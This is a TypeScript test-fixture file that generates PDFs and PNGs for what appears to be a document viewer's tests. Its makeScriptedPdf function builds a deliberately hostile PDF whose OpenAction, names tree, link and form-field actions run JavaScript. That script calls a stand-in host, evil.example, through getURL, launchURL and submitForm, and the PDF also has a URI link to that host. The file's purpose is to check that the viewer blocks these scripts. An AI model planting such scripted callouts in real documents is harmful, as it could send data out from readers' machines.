/** Documents for the tests, generated from code: no binary fixture in the repository. Every call with other text gives other bytes (the server refuses the same bytes twice). */
import { crc32, deflateSync } from 'node:zlib';

/** A one-page PDF with the given lines of text in Helvetica (not embedded: the viewer loads its standard font data from its own origin). */
export function makePdf(lines: readonly string[]): Buffer {
  const escape = (text: string): string => text.replace(/[\\()]/gu, '\\$&').replace(/[^\x20-\x7e]/gu, (char) => `\\${char.charCodeAt(0).toString(8).padStart(3, '0')}`);
  const content = ['BT /F1 20 Tf 50 780 Td 26 TL', ...lines.map((line) => `(${escape(line)}) Tj T*`), 'ET', '0.8 w 50 120 m 545 120 l S', '0.9 0.9 1 rg 50 60 495 40 re f'].join('\n');
  const objects = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    `<< /Length ${Buffer.byteLength(content, 'latin1')} >>\nstream\n${content}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
  ];
  let body = '%PDF-1.4\n';
  const offsets: number[] = [];
  objects.forEach((object, index) => {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const xref = Buffer.byteLength(body, 'latin1');
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((offset) => `${String(offset).padStart(10, '0')} 00000 n \n`).join('')}`;
  body += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(body, 'latin1');
}

/**
 * A one-page PDF that tries everything a PDF can try: JavaScript in the document's OpenAction and its names tree, a link
 * annotation whose action runs JavaScript and one that opens an address, and a form field with an action. The scripts would
 * show an alert, set a flag on the page, and call out to `http://evil.example/`. The viewer must run none of it.
 */
export const SCRIPT_MARKER = 'MARIE-PDF-SCRIPT-RAN';
export function makeScriptedPdf(lines: readonly string[]): Buffer {
  const script = `app.alert('${SCRIPT_MARKER}'); this.getURL('http://evil.example/getURL'); app.launchURL('http://evil.example/launchURL'); this.submitForm('http://evil.example/submitForm'); event.target.ownerDocument.defaultView.__pdfScriptRan = true;`;
  const escape = (text: string): string => text.replace(/[\\()]/gu, '\\$&').replace(/[^\x20-\x7e]/gu, (char) => `\\${char.charCodeAt(0).toString(8).padStart(3, '0')}`);
  const content = ['BT /F1 20 Tf 50 780 Td 26 TL', ...lines.map((line) => `(${escape(line)}) Tj T*`), 'ET'].join('\n');
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R /Names << /JavaScript << /Names [(init) 6 0 R] >> >> /AcroForm << /Fields [8 0 R] >> >>`,
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /Annots [7 0 R 8 0 R 9 0 R] >>',
    `<< /Length ${Buffer.byteLength(content, 'latin1')} >>\nstream\n${content}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
    `<< /S /JavaScript /JS (${escape(script)}) >>`,
    `<< /Type /Annot /Subtype /Link /Rect [50 700 300 740] /Border [0 0 1] /A << /S /JavaScript /JS (${escape(script)}) >> >>`,
    `<< /Type /Annot /Subtype /Widget /FT /Tx /T (field) /Rect [50 640 300 680] /AA << /K << /S /JavaScript /JS (${escape(script)}) >> /F << /S /JavaScript /JS (${escape(script)}) >> >> >>`,
    `<< /Type /Annot /Subtype /Link /Rect [50 580 300 620] /Border [0 0 1] /A << /S /URI /URI (http://evil.example/uri) >> >>`,
  ];
  let body = '%PDF-1.7\n';
  const offsets: number[] = [];
  objects.forEach((object, index) => {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const xref = Buffer.byteLength(body, 'latin1');
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((offset) => `${String(offset).padStart(10, '0')} 00000 n \n`).join('')}`;
  body += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(body, 'latin1');
}

function chunk(type: string, data: Buffer): Buffer {
  const length = Buffer.alloc(4);
  length.writeUInt32BE(data.length);
  const body = Buffer.concat([Buffer.from(type, 'latin1'), data]);
  const crc = Buffer.alloc(4);
  crc.writeUInt32BE(crc32(body));
  return Buffer.concat([length, body, crc]);
}

/** A PNG of coloured stripes; `seed` changes the colours (and so the bytes). */
export function makePng(width: number, height: number, seed: number): Buffer {
  const rows: Buffer[] = [];
  for (let y = 0; y < height; y += 1) {
    const row = Buffer.alloc(1 + width * 3);
    for (let x = 0; x < width; x += 1) {
      const stripe = Math.floor(y / 16) % 2 === 0;
      row[1 + x * 3] = stripe ? (60 + seed * 37) % 256 : 235;
      row[2 + x * 3] = stripe ? (90 + x / 4 + seed * 11) % 256 : 235;
      row[3 + x * 3] = stripe ? 160 : 235;
    }
    rows.push(row);
  }
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 8; // bit depth
  header[9] = 2; // RGB
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', header),
    chunk('IDAT', deflateSync(Buffer.concat(rows))),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}
